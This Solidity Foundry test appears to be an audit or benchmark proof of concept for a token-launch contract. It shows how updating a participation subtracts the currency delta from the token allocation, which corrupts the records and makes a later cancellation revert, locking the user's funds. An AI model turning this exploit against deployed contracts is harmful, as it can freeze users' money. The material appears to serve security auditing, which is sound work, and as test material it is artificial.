// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_252_L07_r1 is ExhibitHarness {
    bytes32 constant GID = "ch72gsb320000udocl363eofy";
    bytes32 constant UID = "cm6o2tm1300003b74dsss1s7q";
    bytes32 constant P1 = "cm6o2sldi00003b74facm5z9n";
    bytes32 constant P2 = "attackerparticipation00002";

    function _doParticipate(address u, bytes32 pid, uint256 tokenAmount) internal {
        ParticipationRequest memory r = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GID,
            launchParticipationId: pid,
            userId: UID,
            userAddress: u,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.startPrank(u);
        currency.approve(address(launch), _getCurrencyAmount(GID, address(currency), tokenAmount));
        launch.participate(r, sig);
        vm.stopPrank();
    }

    function _doUpdate(address u, bytes32 prevId, bytes32 newId, uint256 tokenAmount) internal {
        UpdateParticipationRequest memory r = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GID,
            prevLaunchParticipationId: prevId,
            newLaunchParticipationId: newId,
            userId: UID,
            userAddress: u,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(r));
        vm.prank(u);
        launch.updateParticipation(r, sig);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1); // manager configures a token price of 2 currency/token

        _setupLaunchGroup();

        // Manager sets price = 2 currency per token (ordinary config)
        vm.prank(manager);
        launch.setLaunchGroupCurrency(
            GID, address(currency), CurrencyConfig({tokenPriceBps: 2 * 10 ** currency.decimals(), isEnabled: true})
        );

        _victim(user1);
        _attacker(user1);
        _protocol(address(launch));
        _measureToken(address(currency));

        // Attacker participates: 1000 tokens, pays 2000 currency; recorded userTokens = 1000
        _doParticipate(user1, P1, 1000 * 10 ** launch.tokenDecimals());
        assertEq(launch.getUserTokensByLaunchGroup(GID, UID), 1000 * 10 ** launch.tokenDecimals());

        // Attacker updates down to 800 tokens: refund = 400 currency, token delta = 200.
        // Buggy code subtracts the CURRENCY delta (400) from userTokens -> 600, not 800.
        _doUpdate(user1, P1, P2, 800 * 10 ** launch.tokenDecimals());

        uint256 recorded = launch.getUserTokensByLaunchGroup(GID, UID);
        // Harmful outcome: recorded allocation corrupted (600 instead of 800)
        assertEq(recorded, 600 * 10 ** launch.tokenDecimals(), "userTokens not corrupted by currency delta");
        assertTrue(
            launch.getParticipationInfo(P2).tokenAmount == 800 * 10 ** launch.tokenDecimals(),
            "actual token amount is 800"
        );

        // Consequence: user's funds are locked. Cancel of P2 does userTokens(600) - tokenAmount(800) -> underflow revert.
        CancelParticipationRequest memory cr = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: GID,
            launchParticipationId: P2,
            userId: UID,
            userAddress: user1,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory csig = _signRequest(abi.encode(cr));
        vm.prank(user1);
        (bool ok,) = address(launch).call(abi.encodeWithSelector(Launch.cancelParticipation.selector, cr, csig));
        assertFalse(ok, "victim can still cancel; accounting not corrupted enough to lock funds");
    }
}
